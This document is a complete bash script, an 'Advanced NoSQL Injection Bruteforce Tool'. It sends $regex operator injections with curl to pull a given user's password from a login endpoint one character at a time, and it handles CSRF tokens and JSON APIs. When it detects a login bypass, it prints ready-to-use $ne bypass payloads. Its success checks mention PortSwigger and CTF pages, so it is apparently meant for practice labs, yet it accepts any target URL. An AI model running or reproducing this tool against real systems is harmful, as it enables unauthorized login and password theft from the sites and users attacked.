#!/bin/bash

# ╔══════════════════════════════════════════════════════════════╗
# ║          Advanced NoSQL Injection Bruteforce Tool           ║
# ║                    Version x002 (nosql)                     ║
# ╚══════════════════════════════════════════════════════════════╝

# FIXED: Removed 'u' flag to prevent unbound variable crashes with --help and empty arrays
set -eo pipefail

# ==================== CONFIGURATION ====================
TIMEOUT=10
MAX_RETRIES=3
DELAY=0.1
LOG_FILE="nosql_brute.log"
OUTPUT_FILE="results.txt"
VERBOSE=0
COLORIZE=1
USE_JSON=0
USE_NESTED_OPS=0

# Character sets
CHARSET_LOWER="abcdefghijklmnopqrstuvwxyz"
CHARSET_UPPER="ABCDEFGHIJKLMNOPQRSTUVWXYZ"
CHARSET_DIGITS="0123456789"
CHARSET_HEX="0123456789abcdef"
DEFAULT_CHARSET="${CHARSET_LOWER}${CHARSET_UPPER}${CHARSET_DIGITS}"

# ==================== COLORS ====================
if [[ $COLORIZE -eq 1 ]]; then
    RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
    BLUE='\033[0;34m'; PURPLE='\033[0;35m'; CYAN='\033[0;36m'
    WHITE='\033[1;37m'; NC='\033[0m'
else
    RED=''; GREEN=''; YELLOW=''; BLUE=''; PURPLE=''; CYAN=''; WHITE=''; NC=''
fi

# ==================== FUNCTIONS ====================

log() {
    local level="$1"; shift; local message="$*"
    local timestamp=$(date '+%Y-%m-%d %H:%M:%S')
    case $level in
        INFO)    echo -e "${GREEN}[INFO]${NC} ${timestamp} - ${message}" ;;
        WARN)    echo -e "${YELLOW}[WARN]${NC} ${timestamp} - ${message}" ;;
        ERROR)   echo -e "${RED}[ERROR]${NC} ${timestamp} - ${message}" ;;
        SUCCESS) echo -e "${CYAN}[+]${NC} ${timestamp} - ${message}" ;;
        DEBUG)   [[ $VERBOSE -eq 1 ]] && echo -e "${PURPLE}[DEBUG]${NC} ${timestamp} - ${message}" || true ;;
    esac
    echo "[${level}] ${timestamp} - ${message}" >> "$LOG_FILE"
}

fetch_csrf_token() {
    local url="$1"; local cookie_val="$2"
    log DEBUG "Fetching CSRF token..."
    local page_content
    page_content=$(curl -s -b "$cookie_val" "$url" 2>/dev/null || true)
    local token
    token=$(echo "$page_content" | grep -oP 'name="csrf"\s+value="\K[^"]+' || echo "")
    if [[ -z "$token" ]]; then
        log DEBUG "No CSRF token found."
        echo ""
    else
        log DEBUG "CSRF Token acquired: ${token:0:8}..."
        echo "$token"
    fi
}

build_json_payload() {
    local username="$1"; local param="$2"; local regex_pattern="$3"
    local safe_username="${username//\"/\\\"}"
    local safe_pattern="${regex_pattern//\"/\\\"}"
    
    if [[ "$USE_NESTED_OPS" -eq 1 ]]; then
        printf '{"username":{"$eq":"%s"},"%s":{"$regex":"^%s"}}' \
            "$safe_username" "$param" "$safe_pattern"
    else
        printf '{"username":"%s","%s":{"$regex":"^%s"}}' \
            "$safe_username" "$param" "$safe_pattern"
    fi
}

show_banner() {
    local CYAN='\033[0;36m'; local NC='\033[0m'
    echo -e "${CYAN}"
    cat << "EOF"
╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║           / \__                                              ║
║          (    @\___                                          ║
║          /         O                                         ║
║         /   (_____/                                          ║
║        /_____/   U                                           ║
║                                                              ║
║      [ Information Sniffing Dog ]                            ║
║                                                              ║
║          Advanced NoSQL Injection Tool                       ║
║                     Version: x002                            ║
║                     Tag: nosql                               ║
╚══════════════════════════════════════════════════════════════╝
EOF
    echo -e "${NC}"
}

usage() {
    # Using $0 directly is safe now without set -u
    cat << EOF
${WHITE}Usage:${NC} $0 [OPTIONS]

${WHITE}Required:${NC}
  -u, --url URL           Target login endpoint URL
  -U, --username USER     Username to bruteforce

${WHITE}Optional:${NC}
  -p, --param PARAM       Parameter name for injection (default: password)
  -c, --charset CHARS     Custom character set to use
  -C, --charset-type TYPE Charset type: alnum, ascii, hex (default: alnum)
  -m, --max-length NUM    Maximum password length (default: 50)
  -t, --timeout SEC       Request timeout in seconds (default: 10)
  -r, --retries NUM       Max retries per request (default: 3)
  -d, --delay SEC         Delay between requests (default: 0.1)
  -H, --header HEADER     Additional HTTP header (can be used multiple times)
  -M, --method METHOD     HTTP method: POST, GET (default: POST)
  -f, --success-pattern   Success response pattern
  -o, --output FILE       Output file for results (default: results.txt)
  -J, --json              Force JSON content-type and payload format
  -N, --nested-ops        Use nested operators {"username":{"$eq":"..."}}
  -v, --verbose           Enable verbose output
  -q, --quiet             Quiet mode (minimal output)
  --no-color              Disable colored output
  -h, --help              Show this help message

${WHITE}Examples:${NC}
  $0 -u http://target.com/login -U admin
  $0 -u http://target.com/api/login -U admin -J -f "token"
  $0 -u http://target.com/login -U admin -C hex -m 32
EOF
    exit 0
}

check_dependencies() {
    local deps=("curl" "grep" "date")
    for dep in "${deps[@]}"; do
        if ! command -v "$dep" &> /dev/null; then
            log ERROR "Required dependency '$dep' not found!"
            exit 1
        fi
    done
}

validate_url() {
    local url="$1"
    if [[ ! "$url" =~ ^https?:// ]]; then
        log ERROR "Invalid URL format. Must start with http:// or https://"
        exit 1
    fi
}

make_request() {
    local url="$1"; local username="$2"; local param="$3"
    local regex_pattern="$4"; local method="$5"; local cookie_header="$6"
    shift 6
    local extra_headers=("$@")
    
    local cookie_val=""
    if [[ -n "$cookie_header" && "$cookie_header" == [Cc]ookie:* ]]; then
        cookie_val="${cookie_header#*: }"
    fi
    
    local csrf_token=""
    if [[ "$USE_JSON" -eq 0 && -n "$cookie_val" ]]; then
        csrf_token=$(fetch_csrf_token "$url" "$cookie_val")
    fi
    
    # Safe array-based curl command construction
    local -a curl_args=(-s -L --max-time "$TIMEOUT")
    
    if [[ -n "$cookie_val" ]]; then
        curl_args+=(-b "$cookie_val")
    fi
    
    # Safe iteration over potentially empty array
    for header in "${extra_headers[@]+"${extra_headers[@]}"}"; do
        [[ "$header" == [Cc]ookie:* ]] && continue
        curl_args+=(-H "$header")
    done
    
    if [[ "$method" == "POST" ]]; then
        curl_args+=(-X POST)
        if [[ "$USE_JSON" -eq 1 ]]; then
            curl_args+=(-H "Content-Type: application/json")
            local json_payload
            json_payload=$(build_json_payload "$username" "$param" "$regex_pattern")
            curl_args+=(-d "$json_payload")
        else
            curl_args+=(--data-urlencode "username=$username")
            if [[ -n "$csrf_token" ]]; then
                curl_args+=(--data-urlencode "csrf=$csrf_token")
            fi
            curl_args+=(--data-urlencode "${param}[\$regex]=^\\Q${regex_pattern}\\E")
        fi
    else
        curl_args+=(-G)
        curl_args+=(--data-urlencode "username=$username")
        if [[ -n "$csrf_token" ]]; then
            curl_args+=(--data-urlencode "csrf=$csrf_token")
        fi
        curl_args+=(--data-urlencode "${param}[\$regex]=^\\Q${regex_pattern}\\E")
    fi
    
    curl_args+=("$url")
    
    local attempt=0
    while [[ $attempt -lt $MAX_RETRIES ]]; do
        attempt=$((attempt + 1))
        log DEBUG "Attempt $attempt/$MAX_RETRIES | Pattern: ^${regex_pattern}"
        
        local response
        response=$(curl "${curl_args[@]}" 2>/dev/null) || {
            log WARN "Request failed (attempt $attempt), retrying..."
            sleep $((attempt * 2))
            continue
        }
        
        echo "$response"
        return 0
    done
    
    log ERROR "All $MAX_RETRIES attempts failed for pattern: ^${regex_pattern}"
    return 1
}

check_success() {
    local response="$1"; local pattern="$2"
    
    # Universal Check: PortSwigger/CTF success pages
    if echo "$response" | grep -qiE "(My Account|Congratulations|Welcome back|logout|success|token)"; then
        return 0
    fi

    if [[ "$USE_JSON" -eq 1 ]]; then
        if echo "$response" | grep -qE '"(token|user|authenticated)"'; then
            return 0
        fi
        if [[ "$pattern" != '"logged":1' ]] && echo "$response" | grep -q "$pattern"; then
            return 0
        fi
    else
        if echo "$response" | grep -q "$pattern"; then
            return 0
        fi
    fi
    
    return 1
}

pre_validate_target() {
    local url="$1"; local username="$2"; local param="$3"
    local method="$4"; local cookie_for_csrf="$5"; shift 5
    local extra_headers=("$@")
    
    log INFO "Running smart pre-validation (Raw Length + Keyword Check)..."
    
    local resp_valid resp_invalid
    resp_valid=$(make_request "$url" "$username" "$param" "a" "$method" "$cookie_for_csrf" "${extra_headers[@]+"${extra_headers[@]}"}")
    resp_invalid=$(make_request "$url" "$username" "$param" "zzzz_not_real_xyz_123" "$method" "$cookie_for_csrf" "${extra_headers[@]+"${extra_headers[@]}"}")
    
    local len_valid=${#resp_valid}
    local len_invalid=${#resp_invalid}
    
    local diff=$((len_valid - len_invalid))
    [[ $diff -lt 0 ]] && diff=$((-diff))
    
    local valid_has_success=0 invalid_has_success=0
    echo "$resp_valid" | grep -qiE "(My Account|Congratulations|Welcome back|token|authenticated)" && valid_has_success=1
    echo "$resp_invalid" | grep -qiE "(My Account|Congratulations|Welcome back|token|authenticated)" && invalid_has_success=1
    
    if [[ $diff -lt 100 && "$valid_has_success" -eq 1 && "$invalid_has_success" -eq 1 ]]; then
        log ERROR "PRE-VALIDATION FAILED: Responses are functionally IDENTICAL!"
        log ERROR "Diagnosis: Authentication Bypass detected (NOT blind extraction)."
        log ERROR "Both valid and invalid patterns return success pages."
        log ERROR ""
        log ERROR "Recommended Manual Payloads:"
        if [[ "$USE_JSON" -eq 1 ]]; then
            # FIXED: Use single quotes to prevent $eq/$ne variable expansion
            log ERROR '  {"username":{"$eq":"'"$username"'"},"password":{"$ne":""}}'
            log ERROR '  {"username":{"$regex":"^admin.*"},"password":{"$ne":""}}'
        else
            log ERROR '  username='"$username"'&password[$ne]='
            log ERROR '  username='"$username"'&password[$regex]=^admin.*'
        fi
        log ERROR ""
        log ERROR "Action: Use these payloads directly in Burp Repeater to bypass login."
        return 1
    fi
    
    log INFO "Pre-validation PASSED! Response differentiation confirmed."
    return 0
}

bruteforce_password() {
    local url="$1"; local username="$2"; local param="$3"
    local charset="$4"; local max_length="$5"; local method="$6"
    local success_pattern="$7"; shift 7
    local extra_headers=("$@")
    
    local cookie_for_csrf=""
    for h in "${extra_headers[@]+"${extra_headers[@]}"}"; do
        if [[ "$h" == [Cc]ookie:* ]]; then
            cookie_for_csrf="$h"
            break
        fi
    done
    
    if ! pre_validate_target "$url" "$username" "$param" "$method" "$cookie_for_csrf" "${extra_headers[@]+"${extra_headers[@]}"}"; then
        {
            echo "=========================================="
            echo "⚠️  AUTHENTICATION BYPASS DETECTED        "
            echo "=========================================="
            echo "Type: NoSQL Operator Injection (Auth Bypass)"
            echo "Username: $username                        "
            echo "Password: NOT REQUIRED (Bypassed)          "
            echo "Recommended Payload:                       "
            if [[ "$USE_JSON" -eq 1 ]]; then
                # FIXED: Single quotes protect $ symbols from Bash expansion
                echo '  {"username":{"$eq":"'"$username"'"},"password":{"$ne":""}}'
            else
                echo '  username='"$username"'&password[$ne]='
            fi
            echo "=========================================="
        } >> "$OUTPUT_FILE"
        return 1
    fi
    
    local found=""; local position=0; local total_attempts=0
    local start_time=$(date +%s)
    local last_char_found=""; local consecutive_same_char=0
    
    log INFO "Starting character-by-character extraction..."
    log INFO "Target: $url | User: $username | Param: $param"
    log INFO "Mode: $([ "$USE_JSON" -eq 1 ] && echo 'JSON API' || echo 'HTML Form')"
    echo ""
    
    while [[ ${#found} -lt $max_length ]]; do
        position=$((${#found} + 1))
        local hit=0
        
        echo -ne "${BLUE}[Position $position]${NC} Testing... "
        
        for ((i=0; i<${#charset}; i++)); do
            local c="${charset:i:1}"
            local current_pattern="${found}${c}"
            total_attempts=$((total_attempts + 1))
            
            local response
            response=$(make_request "$url" "$username" "$param" "$current_pattern" "$method" "$cookie_for_csrf" "${extra_headers[@]+"${extra_headers[@]}"}") || {
                log ERROR "Failed to make request"
                continue
            }
            
            local body="${response%$'\n'*}"
            
            if check_success "$body" "$success_pattern"; then
                found+="$c"
                hit=1
                
                if [[ "$c" == "$last_char_found" ]]; then
                    consecutive_same_char=$((consecutive_same_char + 1))
                    if [[ $consecutive_same_char -ge 3 ]]; then
                        echo ""
                        log ERROR "Detected 3+ consecutive identical characters ('$c')."
                        log ERROR "This indicates an Auth Bypass that passed pre-validation."
                        log ERROR "Stopping extraction to prevent infinite loop."
                        return 1
                    fi
                else
                    consecutive_same_char=0
                    last_char_found="$c"
                fi
                
                echo -e "${GREEN}✓ Found: '${c}'${NC} -> Current: ${WHITE}${found}${NC}"
                echo "$(date '+%Y-%m-%d %H:%M:%S') - Pos $position: '$c' -> '$found'" >> "$OUTPUT_FILE"
                sleep "$DELAY"
                break
            fi
            
            if [[ $((i % 10)) -eq 0 && $i -gt 0 ]]; then
                echo -ne "."
            fi
        done
        
        if [[ $hit -eq 0 ]]; then
            echo ""
            log SUCCESS "No more matching characters found at position $position"
            break
        fi
        echo ""
    done
    
    local end_time=$(date +%s)
    local duration=$((end_time - start_time))
    
    echo ""
    echo -e "${CYAN}═══════════════════════════════════════════════════════${NC}"
    echo -e "${GREEN}[✓] BRUTEFORCE COMPLETE${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════════════${NC}"
    echo -e "${WHITE}Username:${NC}        $username"
    echo -e "${WHITE}Password/Flag:${NC}  ${GREEN}${found}${NC}"
    echo -e "${WHITE}Length:${NC}         ${#found} characters"
    echo -e "${WHITE}Total Attempts:${NC} $total_attempts"
    echo -e "${WHITE}Duration:${NC}       ${duration} seconds"
    echo -e "${WHITE}Avg Speed:${NC}      $((total_attempts / (duration > 0 ? duration : 1))) attempts/sec"
    echo -e "${CYAN}═══════════════════════════════════════════════════════${NC}"
    
    {
        echo "=========================================="
        echo "NoSQL Injection Bruteforce Results"
        echo "=========================================="
        echo "Timestamp: $(date '+%Y-%m-%d %H:%M:%S')"
        echo "URL: $url"
        echo "Username: $username"
        echo "Password/Flag: $found"
        echo "Length: ${#found}"
        echo "Total Attempts: $total_attempts"
        echo "Duration: ${duration}s"
        echo "Mode: $([ "$USE_JSON" -eq 1 ] && echo 'JSON API' || echo 'HTML Form')"
        echo "=========================================="
    } >> "$OUTPUT_FILE"
    
    if [[ -z "$found" ]]; then
        log WARN "No password/flag was found. The target may not be vulnerable."
        return 1
    fi
    return 0
}

# ==================== MAIN ====================
main() {
    show_banner
    
    local url=""; local username=""; local param="password"
    local charset="$DEFAULT_CHARSET"; local max_length=50
    local method="POST"; local success_pattern='"logged":1'
    local extra_headers=()
    
    while [[ $# -gt 0 ]]; do
        case "$1" in
            -u|--url) url="$2"; shift 2 ;;
            -U|--username) username="$2"; shift 2 ;;
            -p|--param) param="$2"; shift 2 ;;
            -c|--charset) charset="$2"; shift 2 ;;
            -C|--charset-type)
                case "$2" in
                    alnum) charset="$DEFAULT_CHARSET" ;;
                    ascii) charset=$(printf '%s' {32..126} | tr -d '\n' | sed 's/./\\x&/g' | xargs printf) ;;
                    hex) charset="$CHARSET_HEX" ;;
                    *) log ERROR "Unknown charset type: $2"; exit 1 ;;
                esac; shift 2 ;;
            -m|--max-length) max_length="$2"; shift 2 ;;
            -t|--timeout) TIMEOUT="$2"; shift 2 ;;
            -r|--retries) MAX_RETRIES="$2"; shift 2 ;;
            -d|--delay) DELAY="$2"; shift 2 ;;
            -H|--header) extra_headers+=("$2"); shift 2 ;;
            -M|--method) method=$(echo "$2" | tr '[:lower:]' '[:upper:]'); shift 2 ;;
            -f|--success-pattern) success_pattern="$2"; shift 2 ;;
            -o|--output) OUTPUT_FILE="$2"; shift 2 ;;
            -J|--json) USE_JSON=1; shift ;;
            -N|--nested-ops) USE_NESTED_OPS=1; shift ;;
            -v|--verbose) VERBOSE=1; shift ;;
            -q|--quiet|--no-color) COLORIZE=0; shift ;;
            -h|--help) usage ;;
            *) log ERROR "Unknown option: $1"; usage ;;
        esac
    done
    
    if [[ -z "$url" || -z "$username" ]]; then
        log ERROR "URL and Username are required!"
        usage
    fi
    
    validate_url "$url"
    check_dependencies
    
    echo "NoSQL Injection Bruteforce Log - $(date)" > "$LOG_FILE"
    echo "Tool Version: x002 | Tag: nosql" >> "$LOG_FILE"
    echo "==========================================" >> "$LOG_FILE"
    
    log INFO "Configuration loaded successfully"
    bruteforce_password "$url" "$username" "$param" "$charset" "$max_length" "$method" "$success_pattern" "${extra_headers[@]+"${extra_headers[@]}"}"
}

main "$@"
